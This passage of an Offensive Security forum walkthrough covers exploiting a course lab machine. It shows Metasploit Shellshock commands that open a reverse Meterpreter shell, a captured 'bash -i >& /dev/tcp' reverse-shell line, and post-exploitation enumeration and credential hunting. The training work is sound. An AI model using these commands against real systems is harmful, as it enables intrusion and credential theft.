                     exploit/multi/ftp/pureftpd_bash_env_exec               2014-09-24         excellent   Pure-FTPd External Authentication Bash Environ
                     exploit/multi/http/apache_mod_cgi_bash_env_exec        2014-09-24         excellent   Apache mod_cgi Bash Environment Variable Code
                     exploit/multi/http/cups_bash_env_exec                  2014-09-24         excellent   CUPS Filter Bash Environment Variable Code Inj
                     exploit/multi/misc/legend_bot_exec                     2015-04-27         excellent   Legend Perl IRC Bot Remote Code Execution
                     exploit/multi/misc/xdh_x_exec                          2015-12-04         excellent   Xdh / LinuxNet Perlbot / fBot IRC Bot Remote C
                     exploit/osx/local/vmware_bash_function_root            2014-09-24         normal      OS X VMWare Fusion Privilege Escalation via Ba
                     exploit/unix/dhcp/bash_environment                     2014-09-24         excellent   Dhclient Bash Environment Variable Injection (




                  msf >




              We could use "auxiliary/scanner/http/apache_mod_cgi_bash_env", however we have already tested with nmap and
              nikto that the target is vulnerable.
              "exploit/multi/http/apache_mod_cgi_bash_env_exec" looks to be a perfect match for us.



              Let's use it, and see what options we have to configure:

                 Code:
                  msf > use exploit/multi/http/apache_mod_cgi_bash_env_exec
                  msf exploit(apache_mod_cgi_bash_env_exec) > show options


                  Module options (exploit/multi/http/apache_mod_cgi_bash_env_exec):


                     Name             Current Setting    Required   Description
                     ----             ---------------    --------   -----------
                     CMD_MAX_LENGTH   2048               yes        CMD max line length
                     CVE              CVE-2014-6271      yes        CVE to check/exploit (Accepted: CVE-2014-6271, CVE-2014-6278)
                     HEADER           User-Agent         yes        HTTP header to use
                     METHOD           GET                yes        HTTP method to use
                     Proxies                             no         A proxy chain of format type:host:port[,type:host:port][...]
                     RHOST                               yes        The target address
                     RPATH            /bin               yes        Target PATH for binaries used by the CmdStager
                     RPORT            80                 yes        The target port
                     SSL              false              no         Negotiate SSL/TLS for outgoing connections
                     TARGETURI                           yes        Path to CGI script
                     TIMEOUT          5                  yes        HTTP read response timeout (seconds)
                     VHOST                               no         HTTP server virtual host




22 of 32                                                                                                                                  5/10/17, 9:55 AM

## Page 55

Offensive Security's Complete Guide to Alpha - Page 2                              https://forums.offensive-security.com/showthread.php?t=4689&page=2


                  Exploit target:


                     Id   Name
                     --   ----
                     0    Linux x86




              Looks straight forward enough!



              Time to fill in the blanks (and then check everything is okay):
                 Code:
                  msf exploit(apache_mod_cgi_bash_env_exec) > set RHOST 10.11.1.71
                  msf exploit(apache_mod_cgi_bash_env_exec) > set TARGETURI /cgi-bin/admin.cgi
                  msf exploit(apache_mod_cgi_bash_env_exec) > set LHOST 10.11.0.4
                  msf exploit(apache_mod_cgi_bash_env_exec) > set LPORT 443
                  msf exploit(apache_mod_cgi_bash_env_exec) > show options


                  Module options (exploit/multi/http/apache_mod_cgi_bash_env_exec):


                     Name              Current Setting       Required    Description
                     ----              ---------------       --------    -----------
                     CMD_MAX_LENGTH    2048                  yes         CMD max line length
                     CVE               CVE-2014-6271         yes         CVE to check/exploit (Accepted: CVE-2014-6271, CVE-2014-6278)
                     HEADER            User-Agent            yes         HTTP header to use
                     METHOD            GET                   yes         HTTP method to use
                     Proxies                                 no          A proxy chain of format type:host:port[,type:host:port][...]
                     RHOST             10.11.1.71            yes         The target address
                     RPATH             /bin                  yes         Target PATH for binaries used by the CmdStager
                     RPORT             80                    yes         The target port
                     SSL               false                 no          Negotiate SSL/TLS for outgoing connections
                     TARGETURI         /cgi-bin/admin.cgi    yes         Path to CGI script
                     TIMEOUT           5                     yes         HTTP read response timeout (seconds)
                     VHOST                                   no          HTTP server virtual host




                  Exploit target:


                     Id   Name




23 of 32                                                                                                                                 5/10/17, 9:55 AM

## Page 56

Offensive Security's Complete Guide to Alpha - Page 2                              https://forums.offensive-security.com/showthread.php?t=4689&page=2




              Note #1: Don't forget about "show advanced" as well as "show targets" (and going to use whatever the default payload is -
              but we could view them by doing "show payloads").
              Something I personally like to-do is "set VERBOSE true" as you would get more information.

              Note #2: Because I didn't define the payload to use, it will use the default one assigned by Metasploit (this may change
              depending on your version of Metasploit). You can also see the payload values missing from "show options".



              Then it's time to cross fingers...

                 Code:
                  msf exploit(apache_mod_cgi_bash_env_exec) > run
                  [ *] Started reverse TCP handler on 10.11.0.4:443
                  [ *] Command Stager progress - 100.60% done (837/832 bytes)
                  [ *] Transmitting intermediate stager for over-sized stage...(105 bytes)
                  [ *] Sending stage (1495599 bytes) to 10.11.1.71
                  [ *] Meterpreter session 1 opened (10.11.0.4:443 -> 10.11.1.71:41343) at 2016-05-19 22:11:38 +0100
                  meterpreter >




              Woohoo! Reverse shell         .



              Bonus
              We can automate this by doing the following single command:
                 Code:
                  root@kali:~# msfconsole -q -x "use exploit/multi/http/apache_mod_cgi_bash_env_exec;
                  set RHOST 10.11.1.71; set TARGETURI /cgi-bin/admin.cgi;




24 of 32                                                                                                                                 5/10/17, 9:55 AM

## Page 57

Offensive Security's Complete Guide to Alpha - Page 2                                https://forums.offensive-security.com/showthread.php?t=4689&page=2


                  set PAYLOAD linux/x86/meterpreter/reverse_tcp; set LHOST 10.11.0.4; set LPORT 443;
                  run;"
                  RHOST => 10.11.1.71
                  TARGETURI => /cgi-bin/admin.cgi
                  PAYLOAD => linux/x86/meterpreter/reverse_tcp
                  LHOST => 10.11.0.4
                  LPORT => 443
                  [ *] Started reverse TCP handler on 10.11.0.4:443
                  [ *] Command Stager progress - 100.60% done (837/832 bytes)
                  [ *] Transmitting intermediate stager for over-sized stage...(105 bytes)
                  [ *] Sending stage (1495599 bytes) to 10.11.1.71
                  [ *] Meterpreter session 1 opened (10.11.0.4:443 -> 10.11.1.71:41344) at 2016-05-19 22:28:06 +0100

                  meterpreter >




              Last edited by g0tmi1k; 09-27-2016 at 10:34 AM. Reason: typo




              PWB/OSCP (2011) | WiFu/OSWP (2013) | CTP/OSCE (2013) | AWAE (2015) | AWE (2016)



                                                                                                               Reply       Reply With Quote



                05-22-2016,   10:15 AM                                                                                                         #19

                              g0tmi1k                                                                                       Join Date:    Jun 2011
                              Offsec Staff
                                                                                                                            Posts:            462




              Privilege Escalation
              This is "moving up the food chain" until we get to the highest level user on the system. On *nix machines its "root" access.
              Note, a lot of the time, we see students always trying to go straight to the end with root. Privilege escalation, is just becoming
              someone else. You may not be always be able to go directly to it. You may need to be a different user first (*cough* this is in
              the labs *coughs*).



              Information Gathering (Part 1)
              Time to start all over again gathering information.
              We should also be able to confirm any data/information gathered remotely as we now have local access to the box (if it doesn't
              match up - why!).

              With a few basic commands (there's a TON more), we can start to learn a lot about a machine:

                    What's the OS? What version? What architecture?
                         cat /etc/*-release
                         uname -i
                         lsb_release -a (Debian based OSs)

                    Who are we? Where are we?
                         id
                         pwd




25 of 32                                                                                                                                       5/10/17, 9:55 AM

## Page 58

Offensive Security's Complete Guide to Alpha - Page 2                             https://forums.offensive-security.com/showthread.php?t=4689&page=2


                    Who uses the box? What users? (And which ones have a valid shell)
                         cat /etc/passwd
                         grep -vE "nologin|false" /etc/passwd

                    What's currently running on the box? What active network services are there?
                         ps aux
                         netstat -antup

                    What's installed? What kernel is being used?
                         dpkg -l (Debian based OSs)
                         rpm -qa (CentOS / openSUSE )
                         uname -a


              Useful resource: Basic Linux Privilege Escalation

              Then using this information, we can help answer the following:

                    What user files do we have access to?
                    What configurations do we have access to?
                    Any incorrect file permissions?
                    What programs are custom? Any SUID? SGID?
                    What's scheduled to run?
                    Any hardcoded credentials? Where are credentials kept?
                    ...and many many other questions     .


              There's a few automate scripts which can be used to help out, such as LinEnum & unix-privesc-check. These will produce a
              lot of "data", which you will need to convert into "meaningful" information.
              Note, they are "limited" to what is coded into them (maybe additional methods/vectors to search and try. And if they suggest
              exploits, they may not have the latest & greatest exploits) - this is where doing manual work will succeed.

              Enough talk. Let's start.


              First off - what OS is the target?
                 Code:
                  www-data@alpha:/usr/lib/cgi-bin$ cat /etc/*-release
                  cat /etc/*-release
                  DISTRIB_ID=Ubuntu
                  DISTRIB_RELEASE=14.04
                  DISTRIB_CODENAME=trusty
                  DISTRIB_DESCRIPTION="Ubuntu 14.04.1 LTS"
                  NAME="Ubuntu"
                  VERSION="14.04.1 LTS, Trusty Tahr"
                  ID=ubuntu
                  ID_LIKE=debian
                  PRETTY_NAME="Ubuntu 14.04.1 LTS"
                  VERSION_ID="14.04"
                  HOME_URL="http://www.ubuntu.com/"
                  SUPPORT_URL="http://help.ubuntu.com/"
                  BUG_REPORT_URL="http://bugs.launchpad.net/ubuntu/"
                  www-data@alpha:/usr/lib/cgi-bin$

                  www-data@alpha:/usr/lib/cgi-bin$ uname -i
                  uname -i
                  x86_64
                  www-data@alpha:/usr/lib/cgi-bin$




26 of 32                                                                                                                                 5/10/17, 9:55 AM

## Page 59

Offensive Security's Complete Guide to Alpha - Page 2                             https://forums.offensive-security.com/showthread.php?t=4689&page=2




              So the target is Ubuntu 14.04.1 (LTS - Long Term Support). Codename: "Trusty Tahr".
              Using our background knownlege of *nix history, we know Ubuntu is based on Debian.
              ...And this matches what we got from nmap back at the start!
              Target is using a x64 OS.



              Let's find out what user we are (and group permissions), and where we currently are on the file system:

                 Code:
                  www-data@alpha:/usr/lib/cgi-bin$ id
                  id
                  uid=33(www-data) gid=33(www-data) groups=33(www-data)
                  www-data@alpha:/usr/lib/cgi-bin$


                  www-data@alpha:/usr/lib/cgi-bin$ pwd
                  pwd
                  /usr/lib/cgi-bin
                  www-data@alpha:/usr/lib/cgi-bin$




              So the "standard" web server user - without being in any special/different groups. We appear NOT to be in a common web root
              path however.



              Let's now get a list of usernames on the machine - and then see which ones we could login using.

                 Code:
                  www-data@alpha:/usr/lib/cgi-bin$ cat /etc/passwd
                  cat /etc/passwd
                  root:x:0:0:root:/root:/bin/bash
                  daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
                  bin:x:2:2:bin:/bin:/usr/sbin/nologin
                  sys:x:3:3:sys:/dev:/usr/sbin/nologin
                  sync:x:4:65534:sync:/bin:/bin/sync
                  games:x:5:60:games:/usr/games:/usr/sbin/nologin
                  man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
                  lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
                  mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
                  news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
                  uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
                  proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
                  www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin




27 of 32                                                                                                                               5/10/17, 9:55 AM

## Page 60

Offensive Security's Complete Guide to Alpha - Page 2                              https://forums.offensive-security.com/showthread.php?t=4689&page=2


                  backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
                  list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
                  irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
                  gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
                  nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
                  libuuid:x:100:101::/var/lib/libuuid:
                  syslog:x:101:104::/home/syslog:/bin/false
                  mysql:x:102:106:MySQL Server,,,:/nonexistent:/bin/false
                  messagebus:x:103:107::/var/run/dbus:/bin/false
                  landscape:x:104:110::/var/lib/landscape:/bin/false
                  sshd:x:105:65534::/var/run/sshd:/usr/sbin/nologin
                  gibson:x:1000:1000:gibson,,,:/home/gibson:/bin/bash
                  ossec:x:1001:1001::/var/ossec-hids2.8:/bin/false
                  ossecm:x:1002:1001::/var/ossec-hids2.8:/bin/false
                  ossecr:x:1003:1001::/var/ossec-hids2.8:/bin/false
                  www-data@alpha:/usr/lib/cgi-bin$




              So "ossec","ossecm","offsecr" stands out as something (as this is not a "default" user and UID > 1000).
              Looks like "gibson" is the only "non root" user on the machine which we would have a chance to SSH into (based on "/home"
              home directory as well using "/bin/bash" for it's shell) - we may not be able to SSH using this, we would need to check the SSH
              config (/etc/ssh/sshd_config) *cough* this happens on other boxes in the lab *cough*.
              We now have a potential user to start SSH brute forcing - something we can add to our "to try" list.
              Last edited by g0tmi1k; 11-22-2016 at 03:29 PM.




              PWB/OSCP (2011) | WiFu/OSWP (2013) | CTP/OSCE (2013) | AWAE (2015) | AWE (2016)



                                                                                                            Reply       Reply With Quote



                05-22-2016,   01:49 PM                                                                                                     #20




28 of 32                                                                                                                                   5/10/17, 9:55 AM

## Page 61

Offensive Security's Complete Guide to Alpha - Page 2                        https://forums.offensive-security.com/showthread.php?t=4689&page=2


                            g0tmi1k                                                                            Join Date:   Jun 2011
                            Offsec Staff
                                                                                                               Posts:           462




              Privilege Escalation
              Information Gathering (Part 2)
              So what's running on the box currently?:

                 Code:
                  www-data@alpha:/usr/lib/cgi-bin$ ps aux
                  ps aux
                  USER        PID %CPU %MEM   VSZ   RSS TTY    STAT START    TIME COMMAND
                  ...SNIP...
                  root        805 0.0 0.1 14540     944 tty4   Ss+   04:06   0:00 /sbin/getty -8 38400 tty4
                  root        810 0.0 0.1 14540     952 tty5   Ss+   04:06   0:00 /sbin/getty -8 38400 tty5
                  root        816 0.0 0.1 14540     944 tty2   Ss+   04:06   0:00 /sbin/getty -8 38400 tty2
                  root        817 0.0 0.1 14540     948 tty3   Ss+   04:06   0:00 /sbin/getty -8 38400 tty3
                  root        820 0.0 0.1 14540     940 tty6   Ss+   04:06   0:00 /sbin/getty -8 38400 tty6
                  root        853 0.0 0.4 61364 3064 ?         Ss    04:06   0:00 /usr/sbin/sshd -D
                  root        859 0.0 0.0    4368   672 ?      Ss    04:06   0:00 acpid -c /etc/acpi/events -s /var/run/acpid.socket
                  daemon      861 0.0 0.0 19140     164 ?      Ss    04:06   0:00 atd
                  root        862 0.0 0.1 23656 1004 ?         Ss    04:06   0:00 cron
                  mysql       916 0.0 7.1 615736 54180 ?       Ssl   04:06   0:01 /usr/sbin/mysqld
                  root       1053 0.0 0.6 165492 4640 ?        Sl    04:06   0:01 /usr/sbin/vmtoolsd
                  root       1210 0.0 2.6 388668 19832 ?       Ss    04:06   0:00 /usr/sbin/apache2 -k start
                  www-data 1285 0.0 1.0 388700 7736 ?          S     04:06   0:00 /usr/sbin/apache2 -k start
                  www-data 1286 0.0 1.1 388748 8432 ?          S     04:06   0:00 /usr/sbin/apache2 -k start
                  www-data 1287 0.0 1.1 388748 8432 ?          S     04:06   0:00 /usr/sbin/apache2 -k start
                  www-data 1288 0.0 1.1 388748 8432 ?          S     04:06   0:00 /usr/sbin/apache2 -k start
                  www-data 1289 0.0 1.0 388700 7736 ?          S     04:06   0:00 /usr/sbin/apache2 -k start
                  root       1334 0.0 0.0 12840     516 ?      S     04:06   0:00 /var/ossec-hids2.8/bin/ossec-execd
                  ossec      1338 0.0 0.3 14684 2516 ?         S     04:06   0:00 /var/ossec-hids2.8/bin/ossec-analysisd
                  root       1342 0.0 0.0    4580   568 ?      S     04:06   0:00 /var/ossec-hids2.8/bin/ossec-logcollector
                  ossecr     1347 0.0 0.1 31648     908 ?      Sl    04:06   0:00 /var/ossec-hids2.8/bin/ossec-remoted
                  root       1353 0.3 0.2    5348 1712 ?       S     04:06   0:06 /var/ossec-hids2.8/bin/ossec-syscheckd
                  ossec      1356 0.0 0.0 13096     544 ?      S     04:06   0:00 /var/ossec-hids2.8/bin/ossec-monitord
                  root       1360 0.0 0.1 14540     940 tty1   Ss+   04:06   0:00 /sbin/getty -8 38400 tty1
                  www-data 1383 0.0 1.0 388700 7736 ?          S     04:07   0:00 /usr/sbin/apache2 -k start
                  root       1397 0.0 0.0       0     0 ?      S     04:09   0:00 [kauditd]
                  www-data 1419 0.0 0.1      9508 1136 ?       S     04:13   0:00 bash load.sh
                  www-data 1420 0.0 0.1 17960 1444 ?           S     04:13   0:00 /bin/bash -c echo aaaa; bash -i >& /dev/tcp/10.11.0.4/443 0>&1;




29 of 32                                                                                                                         5/10/17, 9:55 AM

## Page 62

Offensive Security's Complete Guide to Alpha - Page 2                                    https://forums.offensive-security.com/showthread.php?t=4689&page=2




              The following parts look interesting to us - as they stand out from the stock/default value, and add on to them being into
              /etc/passwd, this puts "/var/ossec-hids2.8/" into the top of our "to try" list.


                  root 1334 0.0 0.0 12840 516 ? S 04:06 0:00 /var/ossec-hids2.8/bin/ossec-execd
                  ossec 1338 0.0 0.3 14684 2516 ? S 04:06 0:00 /var/ossec-hids2.8/bin/ossec-analysisd
                  root 1342 0.0 0.0 4580 568 ? S 04:06 0:00 /var/ossec-hids2.8/bin/ossec-logcollector
                  ossecr 1347 0.0 0.1 31648 908 ? Sl 04:06 0:00 /var/ossec-hids2.8/bin/ossec-remoted
                  root 1353 0.3 0.2 5348 1712 ? S 04:06 0:06 /var/ossec-hids2.8/bin/ossec-syscheckd




30 of 32                                                                                                                                   5/10/17, 9:55 AM

## Page 63

Offensive Security's Complete Guide to Alpha - Page 2                                     https://forums.offensive-security.com/showthread.php?t=4689&page=2


                    ossec 1356 0.0 0.0 13096 544 ? S 04:06 0:00 /var/ossec-hids2.8/bin/ossec-monitord


              Let's check the network service. It's always good at this point to double check what we found back doing the port scan.
              If there is a service listed here, that wasn't detected, its a good sign there's a firewall rule blocking access (*cough* which
              happens in other lab machine *cough*).

                  Code:
                   www-data@alpha:/usr/lib/cgi-bin$ netstat -antup
                   netstat -antup
                   (Not all processes could be identified, non-owned process info
                    will not be shown, you would have to be root to see it all.)
                   Active Internet connections (servers and established)
                   Proto Recv-Q Send-Q Local Address           Foreign Address                      State       PID/Program name
                   tcp        0      0 127.0.0.1:3306          0.0.0.0:*                            LISTEN      -
                   tcp        0      0 0.0.0.0:22              0.0.0.0:*                            LISTEN      -
                   tcp        0    140 10.11.1.71:55518        10.11.0.4:443                        ESTABLISHED 1421/bash
                   tcp6       0      0 :::80                   :::*                                 LISTEN      -
                   tcp6       0      0 :::22                   :::*                                 LISTEN      -
                   udp        0      0 0.0.0.0:1514            0.0.0.0:*                                        -
                   www-data@alpha:/usr/lib/cgi-bin$




              We can see the "TCP 3306" (default port for MySQL) is using the loopback interface, which is why we couldn't access it. We also
              have a MySQL process listed in "ps aux" as well as it having its own user in /etc/passwd. Plus using our knowledge about the
              system, we know the web application requires MySQL. This means, somewhere in the web application there will be credentials,
              which is used to interact with the service. We will put this right at the top of our "to try" list, for after when we have finished
              running these basic commands (that we recommend to run on every *nix box).

              There's also a single UDP port open that we missed. Everything else is already known about.



              PWB/OSCP (2011) | WiFu/OSWP (2013) | CTP/OSCE (2013) | AWAE (2015) | AWE (2016)



                                                                                                                          Reply       Reply With Quote



                Reply to Thread                                                                            Page 2 of 10      First     1 2 3 4 ...         Last

                                                                                                                           Quick Navigation   10.11.1.71     Top


                                                                    « Previous Thread | Next Thread »




              Posting Permissions

              You may post new threads               BB code is On
              You may post replies                   Smilies are On
              You may post attachments               [IMG] code is On
              You may edit your posts                [VIDEO] code is On
                                                     HTML code is Off

                                                     Forum Rules




              -- Perfexion-Red                                                                          | Contact Us | Offensive Security Training | Archive |




31 of 32                                                                                                                                                    5/10/17, 9:55 AM

## Page 64

Offensive Security's Complete Guide to Alpha - Page 2                         https://forums.offensive-security.com/showthread.php?t=4689&page=2



            All times are GMT. The time now is 04:12 PM.
            Powered by vBulletin® Version 4.2.4
            Copyright © 2017 vBulletin Solutions, Inc. All rights reserved.
            Offensive Security
            Skin designed by: SevenSkins




32 of 32                                                                                                                       5/10/17, 9:55 AM

## Page 65

Offensive Security's Complete Guide to Alpha - Page 3                                   https://forums.offensive-security.com/showthread.php?t=4689&page=3



                                                                                           Welcome, OS-28296    Notifications       My Profile   Settings   Log Out




              What's New?          Forum

            New Posts Private Messages FAQ Calendar Community       Forum Actions    Quick Links


               Forum     Pentesting With Kali   Lab Machines   Public Network   10.11.1.71      Offensive Security's Complete Guide to Alpha

                                                                           Results 21 to 30 of 94    Page 3 of 10      First        1 2 3 4 5 ...           Last
               Reply to Thread

            Thread: Offensive Security's Complete Guide to Alpha

                                                                                                                                Thread Tools     Search Thread


                05-22-2016,   03:35 PM                                                                                                                       #21

                              g0tmi1k                                                                                                   Join Date:      Jun 2011
                              Offsec Staff
                                                                                                                                        Posts:               462




              Privilege Escalation
              Information Gathering (Part 3)
              The next stage would be to see what's installed on the machine.
              The quickest way is to see what packages have been installed (will depend on what OS). Something to also keep in mind,
              anything that has been manually installed/compiled will NOT show up here (might want to check "/var/", "/opt/",
              "/usr/local/src" and "/usr/src/" for common places - else users home folder's or mounted external media etc! - end users
              do crazy things   ).

              There's going to be a lot here, so we take a while to process anything "key":

                 Code:
                  www-data@alpha:/usr/lib/cgi-bin$ dpkg -l
                  ...SNIP...
                  ii apache2                               2.4.7-1ubuntu4                               amd64             Apache HTTP Server
                  ...SNIP...
                  ii apparmor                              2.8.95~2430-0ubuntu5                         amd64             User-space parser utility for AppArmor
                  ii binutils                              2.24-5ubuntu3                                amd64             GNU assembler, linker and binary utilities
                  ...SNIP...
                  ii bsdutils                              1:2.20.1-5.1ubuntu20.1                       amd64             Basic utilities from 4.4BSD-Lite
                  ii build-essential                       11.6ubuntu6                                  amd64             Informational list of build-essential packa
                  ...SNIP...
                  ii coreutils                             8.21-1ubuntu5                                amd64             GNU core utilities
                  ...SNIP...
                  ii cpp-4.8                               4.8.2-19ubuntu1                              amd64             GNU C preprocessor
                  ...SNIP...
                  ii cron                                  3.0pl1-124ubuntu2                            amd64             process scheduling daemon
                  ii curl                                  7.35.0-1ubuntu2                              amd64             command line tool for transferring data wit
                  ii dash                                  0.5.7-4ubuntu1                               amd64             POSIX-compliant shell
                  ...SNIP...
                  ii debianutils                           4.4                                          amd64             Miscellaneous utilities specific to Debian
                  ...SNIP...
                  ii file                                  1:5.14-2ubuntu3.1                            amd64             Determines file type using "magic" numbers
                  ii findutils                             4.4.2-7                                      amd64             utilities for finding files--find, xargs
                  ...SNIP...
                  ii ftp                                   0.17-28                                      amd64             classical file transfer client
                  ii fuse                                  2.9.2-4ubuntu4                               amd64             Filesystem in Userspace
                  ii g++                                   4:4.8.2-1ubuntu6                             amd64             GNU C++ compiler
                  ...SNIP...
                  ii gcc-4.8                               4.8.2-19ubuntu1                              amd64             GNU C compiler
                  ...SNIP...
                  ii gzip                                  1.6-3ubuntu1                                 amd64             GNU compression utilities
                  ...SNIP...
                  ii libc-bin                              2.19-0ubuntu6                                amd64             Embedded GNU C Library: Binaries




              PWB/OSCP (2011) | WiFu/OSWP (2013) | CTP/OSCE (2013) | AWAE (2015) | AWE (2016)



                                                                                                                       Reply           Reply With Quote




1 of 30                                                                                                                                                      5/10/17, 9:57 AM

## Page 66

Offensive Security's Complete Guide to Alpha - Page 3                                 https://forums.offensive-security.com/showthread.php?t=4689&page=3


                05-23-2016,   09:09 AM                                                                                                           #22

                              g0tmi1k                                                                                         Join Date:    Jun 2011
                              Offsec Staff
                                                                                                                              Posts:            462




              Privilege Escalation
              Information Gathering (Part 4)
              So theres PHP, Perl, Python (2 and 3), as well as compilers left on the machine (including "useful" libraries - which is nicer
              than having to cross compile), stuff we can use to transfer files (and extract!) and the exact software versions for services.
              Theres screen/tmux, but they are not running - else they could help us to see how the end user, uses the machine.
              AppArmor is installed, might not be enabled. If it is, could causes issues.
              We notice, the "ossec-*" stuff isn't listed here - which makes sense with what we know (/var/ossec-hids2.8/), as its not using
              "Filesystem Hierarchy Standard (FHS)".

              Useful (but dry) reading: http://www.pathname.com/fhs/pub/fhs-2.3.html



              Last thing is to get the kernel which is being used currently, in case there's any low hanging fruit exploits targeting it:


                 Code:
                  www-data@alpha:/usr/lib/cgi-bin$ uname -a
                  uname -a
                  Linux alpha 3.13.0-32-generic #57-Ubuntu SMP Tue Jul 15 03:51:08 UTC 2014 x86_64 x86_64 x86_64 GNU/Linux
                  www-data@alpha:/usr/lib/cgi-bin$




              Now we have got a basic feel for the target machine, we can start to analyse the data we have collected.
              There is still a ton more questions we can ask ourselves about the target, but let's start on our "to try" list. The first thing would
              be fetching that MySQL credential from the web application, followed up by "what is /var/ossec-hids2.8/").



              So looking for the MySQL credential inside the web application. We have a few options, either start greping for common phrases
              in the source code (grep -R [VALUE] /path/to/folder), looking for common file names that sort values (find /path/to/folder
              -iname '*config*' -o -iname '*setting*), else we can look up the manual of how to install it.
              We have already found the source code to the application on github, back at the start (https://github.com/bigtreecms
              /BigTree-CMS), so let's go back!

              Please note, looking at the master branch of the project, will give you the latest version. This will not match what the target is
              using, so things may be different!

              We soon find the following:




2 of 30                                                                                                                                          5/10/17, 9:57 AM

## Page 67

Offensive Security's Complete Guide to Alpha - Page 3                            https://forums.offensive-security.com/showthread.php?t=4689&page=3




              There's two possible values for us: "./core/config.environment.php" and "./core/config.settings.php". "environment"
              sounds like the system it's been used in and "settings"sound like values used in the application itself. Let's start with
              environment (and its also the first one!)




3 of 30                                                                                                                                   5/10/17, 9:57 AM

## Page 68

Offensive Security's Complete Guide to Alpha - Page 3                               https://forums.offensive-security.com/showthread.php?t=4689&page=3




              Looks like we got lucky first time!
              Let's now check on the target's file system.



              The only thing stopping us currently is knowing where on the file system the web root is! We could take a guess and try
              common values (such as "/var/www/", "/var/www/html/", "/srv/www/", "/home/public_html/" - and various
              mixtures on this). Else we can just use "find / -name "config.environment.php" 2>/dev/null", however we are going to
              look up the web root via the settings based on Apache's configuration.

              The default page for Apache on Debian based OS's is "/etc/apache2/" (CentOS uses "/etc/httpd/").

                 Code:
                  www-data@alpha:/usr/lib/cgi-bin$ cd /etc/apache2/
                  cd /etc/apache2/
                  www-data@alpha:/etc/apache2$

                  www-data@alpha:/etc/apache2$ ls -l
                  ls -l
                  total 80
                  -rw-r--r-- 1 root root 7115 Jan 7          2014 apache2.conf
                  drwxr-xr-x 2 root root 4096 Oct 9          2014 conf-available
                  drwxr-xr-x 2 root root 4096 Oct 9          2014 conf-enabled
                  -rw-r--r-- 1 root root 1782 Jan 3          2014 envvars
                  -rw-r--r-- 1 root root 31063 Jan 3         2014 magic
                  drwxr-xr-x 2 root root 12288 Oct 9         2014 mods-available
                  drwxr-xr-x 2 root root 4096 Oct 9          2014 mods-enabled
                  -rw-r--r-- 1 root root   320 Jan 7         2014 ports.conf
                  drwxr-xr-x 2 root root 4096 Oct 9          2014 sites-available
                  drwxr-xr-x 2 root root 4096 Oct 9          2014 sites-enabled
                  www-data@alpha:/etc/apache2$




4 of 30                                                                                                                              5/10/17, 9:57 AM

## Page 69

Offensive Security's Complete Guide to Alpha - Page 3                          https://forums.offensive-security.com/showthread.php?t=4689&page=3




              A quick grep command, will show all the web root's locations:

                 Code:
                  www-data@alpha:/etc/apache2$ grep -Ri DocumentRoot .
                  grep -Ri DocumentRoot .
                  ./sites-available/000-default.conf:    DocumentRoot /var/www/html
                  ./sites-available/default-ssl.conf:        DocumentRoot /var/www/html
                  ./sites-enabled/000-default.conf:    DocumentRoot /var/www/html
                  www-data@alpha:/etc/apache2$




              Now its time to see what's there:

                 Code:
                  www-data@alpha:/etc/apache2$ cd /var/www/html/
                  cd /var/www/html/
                  www-data@alpha:/var/www/html$

                  www-data@alpha:/var/www/html$ ls -l
                  ls -l
                  total 220
                  -rwxr-xr-x 1 www-data www-data 56699 Oct     3 2014 README.md
                  -rwxr-xr-x 1 www-data www-data 16539 Oct     3 2014 bigtree.sql
                  drwxrwxrwx 2 www-data www-data 4096 May      5 07:44 cache
                  drwxr-xr-x 6 www-data www-data 4096 Oct      3 2014 core
                  drwxrwxrwx 4 www-data www-data 4096 Oct      9 2014 custom
                  -rw-r--r-- 1 www-data www-data 41736 Oct     3 2014 example-site.sql
                  -rwxrwxrwx 1 www-data www-data    42 Oct     9 2014 index.php
                  -rw-r--r-- 1 www-data www-data 28951 Oct     3 2014 install.php.bak
                  -rwxr-xr-x 1 www-data www-data 42436 Oct     3 2014 license.txt
                  drwxrwxrwx 7 www-data www-data 4096 Oct      9 2014 site
                  drwxrwxrwx 7 www-data www-data 4096 May      5 07:45 templates
                  www-data@alpha:/var/www/html$




5 of 30                                                                                                                         5/10/17, 9:57 AM

## Page 70

Offensive Security's Complete Guide to Alpha - Page 3                               https://forums.offensive-security.com/showthread.php?t=4689&page=3




              ...and there's the "./core/" folder!



              What's in it?

                 Code:
                  www-data@alpha:/var/www/html$ cd core/
                  cd core/
                  www-data@alpha:/var/www/html/core$

                  www-data@alpha:/var/www/html/core$ ls -l
                  ls -l
                  total 52
                  drwxr-xr-x 12 www-data www-data 4096 Oct       3   2014 admin
                  ...SNIP...
                  -rwxr-xr-x 1 www-data www-data 5315 Oct        3   2014 config.example.php
                  ...SNIP...
                  www-data@alpha:/var/www/html/core$




              Oh! "config.environment.php" is not there!



              Now, this could be because the version on GitHub is newer that what we are using, so they split out the settings later on. Let's
              have a quick check of the contents:

                 Code:
                  www-data@alpha:/var/www/html/core$ cat config.example.php
                  cat config.example.php
                  < !--?
                      // Time Zone
                      date_default_timezone_set("America/New_York");
                      // Set to false to stop all PHP errors/warnings from showing.
                      $bigtree["config"]["debug"] = true;




6 of 30                                                                                                                                     5/10/17, 9:57 AM

## Page 71

Offensive Security's Complete Guide to Alpha - Page 3                         https://forums.offensive-security.com/showthread.php?t=4689&page=3


                  ...SNIP...

                      // Database info.
                      $bigtree["config"]["db"]["host"] = "[host]";
                      $bigtree["config"]["db"]["name"] = "[db]";
                      $bigtree["config"]["db"]["user"] = "[user]";
                      $bigtree["config"]["db"]["password"] = "[password]";
                  ...SNIP...

                      // "domain" should be http:///www.website.com
                      $bigtree["config"]["domain"] = "[domain]";
                      // "www_root" should be http://www.website.com/location/of/the/site/
                      $bigtree["config"]["www_root"] = "[wwwroot]";
                  www-data@alpha:/var/www/html/core$




              We can see it's the default values, so this cannot be right.



              Time to use grep!

                 Code:
                  www-data@alpha:/var/www/html/core$ cd ../
                  cd ../
